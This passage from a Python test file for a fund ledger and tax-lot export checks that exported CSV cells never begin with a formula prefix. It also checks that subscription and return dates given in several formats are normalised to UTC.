        for exported in (tax.export_disposals_csv(), tax.export_open_lots_csv()):
            parsed = list(csv.reader(io.StringIO(exported)))
            assert len(parsed) == 2
            for row in parsed:
                for cell in row:
                    if cell:
                        assert cell[0] not in CSV_FORMULA_PREFIXES

    def test_utc_datetime_and_iso_string_date_parsing(self) -> None:
        """Accept naive UTC datetime, tz-aware datetime (converted to UTC), date, and ISO string."""
        ledger = FundAdminLedger(ShareClassTerms(min_subscription_usd=Decimal("1000")))
        # 2026-01-02T01:00:00+08:00 == 2026-01-01T17:00:00Z -> UTC date 2026-01-01
        ev1 = ledger.subscribe(
            "LP1",
            Decimal("10000"),
            datetime(2026, 1, 2, 1, 0, 0, tzinfo=timezone(timedelta(hours=8))),
        )
        assert ev1["date"] == "2026-01-01"
        ev2 = ledger.apply_gross_return("0.05", "2026-01-02")
        assert ev2["date"] == "2026-01-02"
        _assert_exact_conservation(ledger)
